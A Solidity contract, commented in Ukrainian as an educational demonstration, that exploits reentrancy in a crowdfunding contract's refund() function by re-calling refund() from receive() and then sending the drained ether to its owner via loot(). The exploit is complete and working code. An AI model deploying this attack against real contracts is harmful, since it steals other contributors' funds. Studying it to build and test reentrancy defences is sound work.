// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IRefundTarget {
    function contribute(uint256 id) external payable;

    function refund(uint256 id) external;
}

/// @title ReentrancyAttacker
/// @notice НАВЧАЛЬНИЙ контракт-атакувальник для демонстрації повторного входу в refund().
/// @dev Робить власний (законний) внесок, а коли кампанія провалена, викликає refund(). У receive()
///      повторно викликає refund(), поки на цільовому контракті вистачає коштів.
contract ReentrancyAttacker {
    IRefundTarget public immutable target;
    uint256 public immutable campaignId;
    address public immutable owner;
    uint256 public deposited;
    uint256 public reentries;

    constructor(address target_, uint256 campaignId_) {
        target = IRefundTarget(target_);
        campaignId = campaignId_;
        owner = msg.sender;
    }

    /// @notice Законний внесок атакувальника в кампанію.
    function fund() external payable {
        deposited += msg.value;
        target.contribute{value: msg.value}(campaignId);
    }

    /// @notice Починає атаку.
    function attack() external {
        target.refund(campaignId);
    }

    receive() external payable {
        if (address(target).balance >= deposited) {
            ++reentries;
            target.refund(campaignId);
        }
    }

    /// @notice Забрати викрадене власнику.
    function loot() external {
        require(msg.sender == owner, "owner only");
        (bool ok, ) = owner.call{value: address(this).balance}("");
        require(ok, "failed");
    }
}
